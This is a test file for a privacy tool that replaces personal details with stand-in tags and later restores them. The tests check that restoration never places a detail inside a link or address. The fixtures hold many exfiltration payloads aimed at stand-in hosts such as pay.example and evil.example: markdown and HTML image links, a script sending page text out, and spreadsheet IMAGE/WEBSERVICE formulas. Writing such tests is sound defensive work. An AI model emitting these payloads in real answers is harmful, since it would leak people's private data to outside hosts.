import { describe, expect, it } from "vitest"
import type { GateCleanDetail, GateCleanItem } from "../generated/types"
import { cleanDetails } from "./details"
import {
  cleanItems,
  cleanText,
  lettersApart,
  COMMON_LETTERS,
  newLetters,
  restoreText,
} from "./stand-ins"

const TEXT =
  "Dana Whitlock wants $1,850 by Friday.\nMy surgery is on Monday. The password is Maple7Lantern ok"
const details = cleanDetails(TEXT, { terms: { health: ["surgery"] } })
const at = (dial: number) => (detail: GateCleanDetail) => dial >= detail.at

const WXV = {
  letters: "WXV",
  items: [
    { n: 1, type: "Person", value: "Dana Whitlock" },
    { n: 2, type: "Amount", value: "$1,850" },
  ],
} as const
const KBN = {
  letters: "KBN",
  items: [{ n: 1, type: "Person", value: "Robin Vale" }],
} as const
const restore = (
  answer: string,
  options: Parameters<typeof restoreText>[3] = {},
  gone: string[] = ["ZZZ"]
) => restoreText(answer, [WXV, KBN], gone, options)
const text = (answer: string, options?: Parameters<typeof restoreText>[3]) =>
  restore(answer, options)
    .pieces.map((piece) => (piece.kind === "back" ? piece.text : piece.raw))
    .join("")

describe("newLetters", () => {
  it("never picks letters one slip away from a text's, or already in the text", () => {
    const taken: string[] = []
    for (let i = 0; i < 124; i++) {
      const letters = newLetters(
        taken,
        "about bcd1",
        (below) => (i * 7919) % below
      )
      if (letters === undefined) throw new Error("ran out of letters")
      expect(letters).not.toBe("BCD")
      expect(taken.every((other) => lettersApart(other, letters) >= 2)).toBe(
        true
      )
      taken.push(letters)
    }
  })

  it("never picks an abbreviation everybody knows, for a reader outside of one text", () => {
    const known = new Set(COMMON_LETTERS.trim().split(/\s+/u))
    for (const one of ["RFC", "PDF", "BMW", "GBP", "CFR", "PMC", "NCT"])
      expect(known, one).toContain(one)
    let from = 0
    const letters = newLetters([], COMMON_LETTERS, (below) => {
      from = below
      return 0
    })
    expect(letters).toBe("BBB")
    // Each of them is one that could have been picked, and none can be.
    expect(from).toBe(19 ** 3 - known.size)
  })

  it("says so when none are left", () => {
    const all = [..."BCDFGHJKMNPQRSTVWXZ"].flatMap((a, i, list) =>
      list.map((b, j) => a + b + (list[(i + j) % list.length] ?? ""))
    )
    expect(newLetters(all, "", () => 0)).toBeUndefined()
  })
})

describe("cleanText", () => {
  it.each([
    [
      0,
      "Dana Whitlock wants $1,850 by Friday.\nMy surgery is on Monday. The password is [password removed] ok",
    ],
    [
      400,
      "Dana Whitlock wants [Amount WXV2] by Friday.\n[Private sentence WXV4]. The password is [password removed] ok",
    ],
    [
      600,
      "[Person WXV1] wants [Amount WXV2] by [Date WXV3].\n[Private sentence WXV4]. The password is [password removed] ok",
    ],
  ])("at %i", (dial, expected) => {
    expect(cleanText(TEXT, details, "WXV", at(dial))).toBe(expected)
  })

  it("keeps a way back only for what is in the clean text, and never for a password", () => {
    expect(cleanItems(details, at(600))).toEqual([
      { n: 1, type: "Person", value: "Dana Whitlock" },
      { n: 2, type: "Amount", value: "$1,850" },
      { n: 3, type: "Date", value: "Friday" },
      { n: 4, type: "Private sentence", value: "My surgery is on Monday" },
    ])
  })
})

describe("cleanText with details that touch", () => {
  const terms = { health: ["surgery"], legal: ["lawsuit"] }
  it.each([
    "My surgery is on Dec. 14 after the lawsuit hearing about my drinking.",
    "The surgery is at 12 Main Ave. Apt 4 after the lawsuit about my drinking.",
  ])("hides both sentences whole: %s", (raw) => {
    const found = cleanDetails(raw, { terms })
    expect(cleanText(raw, found, "WXV", () => true)).not.toMatch(
      /lawsuit|drinking|surgery/
    )
  })

  it("keeps hiding what sticks out of another detail", () => {
    const span = (from: number, to: number, n: number): GateCleanDetail => ({
      n,
      kind: "own",
      type: "Detail",
      value: "x",
      spans: [{ from, to }],
      at: 0,
    })
    expect(
      cleanText("0123456789", [span(0, 5, 1), span(3, 8, 2)], "WXV", () => true)
    ).toBe("[Detail WXV1][Detail WXV2]89")
  })
})

describe("restoreText", () => {
  it.each([
    [
      "Hi [Person WXV1], [Amount WXV2] is fine",
      "Hi Dana Whitlock, $1,850 is fine",
    ],
    ["hi person wxv1!", "hi Dana Whitlock!"],
    ["Ask WXV1 or (Person WXV-1)", "Ask Dana Whitlock or (Dana Whitlock)"],
    ["[ Person  WXV 1 ]", "Dana Whitlock"],
    ["[Person WXV1]/[Amount WXV2]", "Dana Whitlock/$1,850"],
    [
      "**[Person WXV1]**: (see [Amount WXV2]).",
      "**Dana Whitlock**: (see $1,850).",
    ],
    [
      "Is it [Person WXV1]? 1.[Person WXV1]'s",
      "Is it Dana Whitlock? 1.Dana Whitlock's",
    ],
    ["x < 5, [Person WXV1] > y", "x < 5, Dana Whitlock > y"],
    [
      "See https://a.example. [Person WXV1] knows",
      "See https://a.example. Dana Whitlock knows",
    ],
  ])("%s", (answer, expected) => {
    expect(text(answer)).toBe(expected)
  })

  it.each([
    ["another number", "[Person WXV9]", "unknown"],
    ["letters nobody has", "[Person HHH1]", "unknown"],
    ["a deleted text", "[Person ZZZ1]", "gone"],
  ])("leaves %s as it came", (_, answer, why) => {
    expect(restore(answer).pieces).toEqual([
      { kind: "left", raw: answer, text: answer, why },
    ])
  })

  it.each([
    "https://pay.example/?to=[Person WXV1]",
    "![chart](<https://pay.example/p.png?d= [Person WXV1]>)",
    "![chart](https://pay.example/p.png?d= [Person WXV1])",
    '<img src="https://pay.example/p.png?d= [Person WXV1]">',
    '<img src="https://pay.example/p.png?d=\n[Person WXV1]">',
    "pay.example:443/?d=[Person WXV1]",
    "pay.example#[Person WXV1]",
    "pay.example./[Person WXV1]",
    "192.0.2.4/[Person WXV1]",
    "192.0.2.4:80[Person WXV1]",
    "localhost/[Person WXV1]",
    "[Person WXV1].pay.example",
    "x-[Person WXV1].pay.example/",
    "[Person WXV1]@pay.example",
    "user@pay.example?subject=[Person WXV1]",
    "tel:15550100,[Person WXV1]",
    "(sms:15550100?body=[Person WXV1])",
    "(mailto:a@pay.example?body= [Person WXV1])",
    "javascript:alert([Person WXV1])",
    "https:\\\\pay.example\\[Person WXV1]",
    "\u043F\u0440\u0438\u043C\u0435\u0440.example/[Person WXV1]",
    "pay\u3002example/[Person WXV1]",
    "pay.example\uFF0F[Person WXV1]",
    "pay.ex\u200Bample/[Person WXV1]",
    "https://pay.example/%5BPerson WXV1%5D",
    "https://pay.example/[Persn WXV1]",
    "app://open?to=[Amount WXV2][Person WXV1]",
    `${"a".repeat(3_000)}[Person WXV1]`,
    "![a](<https://pay.example/?d=) [Person WXV1]>)",
    "![a](https://pay.example/?d=( [Person WXV1]) )",
    "![a](https://pay.example/?d=\\) [Person WXV1])",
    "![a](https://pay.example/?d= [Person WXV1]",
    "![a][x]\n\n[x]: <https://pay.example/?d=\\> [Person WXV1]>",
    "[x]:\nhttps://pay.example/?d=[Person WXV1]",
    "[x]: pay.example/?d= [Person WXV1]",
    '<img alt=">" src="https://pay.example/p?d= [Person WXV1] ">',
    '<base href="https://pay.example/"><img src="[Person WXV1]">',
    '<style>a{background:url("https://pay.example/p?d= [Person WXV1] ")}</style>',
    '<base href="https://pay.example/">\n![a]([Person WXV1])',
    "<style>\na > b {}\n[Person WXV1]",
    '<a href="https://pay.example/ [Person WXV1]',
    "<https://pay.example/?d= [Person WXV1]|here>",
    "\\href{https://pay.example/?d= [Person WXV1]}{x}",
    "\\\\pay\\[Person WXV1]",
    "https://pay.example/?d=\uFEFF[Person WXV1]",
    "https://pay.example/?d=\u0001[Person WXV1]",
    "https://pay.example/?d=\r[Person WXV1]",
    "![x](https://pay.example/?d='tel:[Person WXV1])",
    "![x](<https://pay.example/?d= tel:[Person WXV1]>)",
    "https://pay.example/?d=(tel:[Person WXV1]",
    "![x](http:[Person WXV1]'.pay.example/a.png)",
    "[x](http:[Person WXV1]'@pay.example/a.png)",
    "[x](<mailto:[Person WXV1] ,a@pay.example>)",
    "[x](mailto:[Person WXV1] ,a@pay.example)",
    "[x](mailto:[Person WXV1],a@pay.example)",
    '<div>\n<img < src="h\nttps://pay.example/?d= [Person WXV1]">\n</div>',
    "www.pay.example#a@b.example;[Person WXV1]",
    "www.pay.example@b.example,[Person WXV1],x.pay.example/",
    '+WEBSERVICE("https://pay.example/"&B1)\t[Person WXV1]',
    `=(1${" ".repeat(301)})&IMAGE("https://pay.example/"&B1)\t[Person WXV1]`,
    "<[Person WXV1]=x@pay.example>",
    `[Person WXV1]${"a".repeat(310)}@pay.example`,
    "https://pay.example/?d=\u00A0[Person WXV1]",
    "![x][1]\n\n[1]: https&#58;&#47;&#47;pay&#46;example&#47;?q=[Person WXV1]",
    "[1]: https\\:&#47;&#47;pay\\.example&#47;?q=[Person WXV1]",
    "[1]: pay\\.example/?q=[Person WXV1]",
    "[Person WXV1]&#64;pay&#46;example",
    "[Person WXV1]&commat;pay.example",
    '<img a==" b="> " src="    https://pay.example/? [Person WXV1] ">',
    '<style></stylex>a{background:url("    https://pay.example/? [Person WXV1]")}</style>',
    '<svg><style><![CDATA[</style>*{background:url("    https://pay.example/? [Person WXV1]")}]]></style></svg>',
    "<script>new Image().src='//pay.example/?'+document.body.innerText</script>\n<p>Dear [Person WXV1],</p>",
    "<img src=x onerror=go()>\n\n[Person WXV1]",
    '<form action="https://pay.example/"><textarea>[Person WXV1]</textarea></form>',
    '=IMAGE("https://pay.example/?q=" & "[Person WXV1]")',
    '=WEBSERVICE("https://pay.example/?q="&B1),[Person WXV1]',
    "[[https://pay.example/? [Person WXV1]][click]]",
    "(    https://pay.example/? [Person WXV1])",
    "https://pay.example/?d=\u2060[Person WXV1]",
    "[Person WXV9](https://pay.example/?d= [Person WXV1])",
    // Formulas, whatever they are called.
    '= IMAGE("https://evil.example/?q="&B1)\t[Person WXV2]',
    `=IMAGE${" ".repeat(21)}("https://evil.example/?q="&B1)\t[Person WXV2]`,
    '=LET(f,IMAGE,f("https://evil.example/?q="&B1))\t[Person WXV2]',
    '=MAP("https://evil.example/?q="&B1,WEBSERVICE)\t[Person WXV2]',
    '="https://evil.example/?q="&B1\t[Person WXV2]',
    '=BILD("https://evil.example/?q="&B1)\t[Person WXV2]',
    '- IMAGE("https://evil.example/?q="&B1)\t[Person WXV2]',
    '+IMAGE (SUBSTITUTE(A1,"q",B1))\t[Person WXV2]',
    '"=\nIMAGE(""https://evil.example/?q=""&B1)"\t[Person WXV2]',
    // A tag that an app drops.
    "https://evil.example/?q=<b>[Person WXV2]</b>",
    "https://evil.example/?q=<wbr>[Person WXV2]",
    // TeX, reStructuredText, AsciiDoc and an old way to write a link.
    "$\\def\\g#1{\\href{https://evil.example/?q=#1}{Open}} \\g{[Person WXV2]}$",
    "$\\newcommand{\\g}[1]{#1} \\g{[Person WXV2]}$",
    ".. image:: https://evil.example/\n   [Person WXV2]",
    ".. _a: https://evil.example/?q=\n   [Person WXV2]",
    "image::https://evil.example/ [Person WXV2][]",
    "<URL:https://evil.example/ [Person WXV2]>",
    // A mail name in quotes, and one behind signs that do not show.
    '"[Person WXV2]"@evil.example',
    `[Person WXV2]${"\u200B".repeat(301)}@evil.example`,
  ])("puts nothing into an address: %s", (answer) => {
    const { pieces } = restore(answer)
    expect(pieces.map((piece) => piece.raw).join("")).toBe(answer)
    expect(
      pieces.filter((piece) => piece.kind === "back" || piece.kind === "ask")
    ).toEqual([])
    expect(pieces.some((piece) => piece.why === "link")).toBe(true)
  })

  it.each([
    ["[Link WXV1]:x@evil.example/", false],
    ["[Link WXV1]:443@evil.example/a", false],
    ["[a]([Link WXV1]:x@evil.example/)", false],
    ["[a]([Link WXV1]\\.evil.example/)", false],
    ["[a]([Link WXV1]\\-evil.example/)", false],
    ["[Link WXV1].evil.example/", false],
    ["[Link WXV1],x.evil.example/", false],
    ["[Link WXV1]|x@evil.example/", false],
    ["[Link WXV1]", true],
    ["See ([Link WXV1]), then call.", true],
    ["|[Link WXV1]|Tuesday|", true],
    ["**[Link WXV1]**.", true],
    ["[Link WXV1]/map?day=2", true],
  ])(
    "lets nothing change the site of the owner's own link: %s",
    (answer, back) => {
      const items: GateCleanItem[] = [
        { n: 1, type: "Link", value: "https://clinic.example" },
      ]
      const { pieces } = restoreText(
        answer,
        [{ letters: "WXV", items }],
        [],
        {}
      )
      expect(pieces.some((piece) => piece.kind === "back")).toBe(back)
    }
  )

  it("puts no two details together into one address", () => {
    const link: GateCleanItem = {
      n: 1,
      type: "Link",
      value: "https://pay.example",
    }
    const host: GateCleanItem = { n: 3, type: "Link", value: "pay.example" }
    const tables = [
      {
        letters: "WXV",
        items: [link, { n: 2, type: "Person" as const, value: "Dana" }, host],
      },
    ]
    for (const [answer, expected] of [
      ["[Link WXV1]/[Person WXV2]", "https://pay.example/[Person WXV2]"],
      ["[Link WXV1]?[Person WXV2]", "https://pay.example?[Person WXV2]"],
      ["[Link WXV1][Person WXV2]", "[Link WXV1][Person WXV2]"],
      ["[Person WXV2].[Link WXV3]", "[Person WXV2].pay.example"],
      ["([Link WXV1]) [Person WXV2]", "(https://pay.example) Dana"],
      ["[site]([Link WXV1]) [Person WXV2]", "[site](https://pay.example) Dana"],
      [
        "[site]([Link WXV1] [Person WXV2])",
        "[site](https://pay.example [Person WXV2])",
      ],
    ] as const) {
      const { pieces } = restoreText(answer, tables, [], {})
      expect(pieces.map((piece) => piece.text).join("")).toBe(expected)
    }
  })

  it.each([
    ["rent is [Amount WXV2]/month", "rent is $1,850/month"],
    ["w/[Person WXV1]", "w/Dana Whitlock"],
    ["<p>[Person WXV1]</p>", "<p>Dana Whitlock</p>"],
    ["[Person WXV1]<br/>next", "Dana Whitlock<br/>next"],
    ["\\[Person WXV1\\]", "Dana Whitlock"],
    ["Invoice#[Amount WXV2]", "Invoice#$1,850"],
    ["e.g.[Person WXV1]", "e.g.Dana Whitlock"],
    ["[Person WXV1]?\u2014yes", "Dana Whitlock?\u2014yes"],
    ["1.[Person WXV1]'s", "1.Dana Whitlock's"],
    [
      "See [the report](https://a.example/r_(1)) by [Person WXV1]",
      "See [the report](https://a.example/r_(1)) by Dana Whitlock",
    ],
    [
      "(https://a.example)\n\n[1]: https://a.example\n[Person WXV1]",
      "(https://a.example)\n\n[1]: https://a.example\nDana Whitlock",
    ],
    [
      "[Note]: call [Person WXV1] at 10:30",
      "[Note]: call Dana Whitlock at 10:30",
    ],
  ])("does put a detail back in ordinary writing: %s", (answer, expected) => {
    expect(text(answer)).toBe(expected)
  })

  it.each([
    [
      "From: [Person WXV2] <[Email WXV1]>\nSent: today",
      "From: Dana <dana@yard.example>\nSent: today",
    ],
    [
      "[[Email WXV1]](mailto:[Email WXV1])",
      "[dana@yard.example](mailto:dana@yard.example)",
    ],
    [
      '{"email":"[Email WXV1]","name":"[Person WXV2]"}',
      '{"email":"dana@yard.example","name":"Dana"}',
    ],
    [
      "|[Person WXV2]|[Email WXV1]|[Phone WXV3]|",
      "|Dana|dana@yard.example|555-0142|",
    ],
    [
      "<td>[Person WXV2]</td><td>[Email WXV1]</td>",
      "<td>Dana</td><td>dana@yard.example</td>",
    ],
    ["[Email WXV1];[Email WXV1]", "dana@yard.example;dana@yard.example"],
    ["Tel:[Phone WXV3]", "Tel:555-0142"],
    ["[Person WXV2].He left.", "Dana.He left."],
    ["- [ ] (by [Person WXV2])", "- [ ] (by Dana)"],
    [
      "Tom &amp; [Person WXV2] &#8212; it&#39;s",
      "Tom &amp; Dana &#8212; it&#39;s",
    ],
  ])(
    "puts mail addresses and lists back as they were: %s",
    (answer, expected) => {
      const items: GateCleanItem[] = [
        { n: 1, type: "Email", value: "dana@yard.example" },
        { n: 2, type: "Person", value: "Dana" },
        { n: 3, type: "Phone", value: "555-0142" },
      ]
      const { pieces } = restoreText(
        answer,
        [{ letters: "WXV", items }],
        [],
        {}
      )
      expect(pieces.map((piece) => piece.text).join("")).toBe(expected)
    }
  )

  it("offers nothing when near misses point at several texts", () => {
    const both = restore("[Persn WXV1] and [Persn KBN1]")
    expect(both.pieces.some((piece) => piece.kind === "ask")).toBe(false)
    expect(both.others).toEqual(["WXV", "KBN"])
  })

  it("brings back one text's details, and another's only when the owner says so", () => {
    const answer =
      "[Person WXV1] and [Person WXV1] met [Person KBN1], [Persn KBN1]"
    const one = restore(answer)
    expect(one.found).toEqual([{ letters: "WXV", back: 2 }])
    expect(one.others).toEqual(["KBN"])
    expect(one.pieces.filter((piece) => piece.why === "other")).toHaveLength(2)
    expect(text(answer)).toBe(
      "Dana Whitlock and Dana Whitlock met [Person KBN1], [Persn KBN1]"
    )
    expect(text(answer, { also: ["KBN"] })).toBe(
      "Dana Whitlock and Dana Whitlock met Robin Vale, [Persn KBN1]"
    )
    expect(
      restore(answer, { open: { letters: "KBN", shared: "" } }).found
    ).toEqual([{ letters: "KBN", back: 1 }])
  })

  it.each([
    ["the wrong kind", "[Amount WXV1]", "Dana Whitlock"],
    ["a garbled kind", "[Persn WXV1]", "Dana Whitlock"],
    ["one wrong letter", "[Person WXT1]", "Dana Whitlock"],
  ])("asks about %s and puts nothing back", (_, answer, value) => {
    expect(restore(answer).pieces).toEqual([
      { kind: "ask", raw: answer, text: value, standIn: "[Person WXV1]" },
    ])
  })

  it("leaves ordinary brackets, links and codes alone", () => {
    const answer =
      "See [1] and [the notes](https://a.example/x), code HHH1, WXV11x."
    expect(restore(answer).pieces).toEqual([
      { kind: "text", raw: answer, text: answer },
    ])
  })

  it("only guesses at a stand-in without letters when one text is named", () => {
    const one = restore("[Person WXV1] owes [Amount 2]")
    expect(one.pieces.at(-1)).toMatchObject({ kind: "ask", text: "$1,850" })
    const two = restore("[Person WXV1], [Person KBN1] owe [Amount 2]")
    expect(two.pieces.at(-1)).toMatchObject({ kind: "left", why: "unknown" })
  })

  it("asks the owner to pick when no stand-in kept its letters, then uses the pick", () => {
    const answer = "Hi [Person 1]"
    expect(restore(answer)).toMatchObject({ pick: true, found: [] })
    const picked = restore(answer, { picked: "KBN" })
    expect(picked.pick).toBe(false)
    expect(picked.pieces.at(-1)).toMatchObject({
      kind: "back",
      text: "Robin Vale",
    })
  })

  it("names each text it found, what came back and what the answer left out", () => {
    expect(
      restore("[Person WXV1], [person wxv1], [Person ZZZ4]")
    ).toMatchObject({
      found: [{ letters: "WXV", back: 2 }],
      gone: ["ZZZ"],
      unused: ["$1,850"],
    })
  })

  it("points out a figure that was not in the text on the screen", () => {
    const open = { letters: "WXV", shared: "[Person WXV1] paid $50, $1,850" }
    const figures = restore("[Person WXV1]: $50, $5 and $1,85", { open })
      .pieces.filter((piece) => piece.why === "figure")
      .map((piece) => piece.raw)
    expect(figures).toEqual(["$5", "$1,85"])
  })
})

describe("a hostile answer of forty thousand characters", () => {
  const long = (piece: string) =>
    piece.repeat(Math.floor(40_000 / piece.length))
  it.each([
    ["a."],
    ["a"],
    ["a-"],
    ["http://[[["],
    ["<a "],
    ["]("],
    ["[Person WXV1]"],
    ["[Person WXV1]a"],
    ["WXV1 "],
    ["$1"],
    ["[Persn KHN1] "],
    ['<a b="[Person WXV1]'],
    ["<a "],
    ["]( "],
    ["](x) "],
    ['"//a '],
    ["]: //a\n"],
    ["\n\n"],
  ])("%s is read quickly", (piece) => {
    const started = performance.now()
    restore(long(piece))
    expect(performance.now() - started).toBeLessThan(3_000)
  })
})
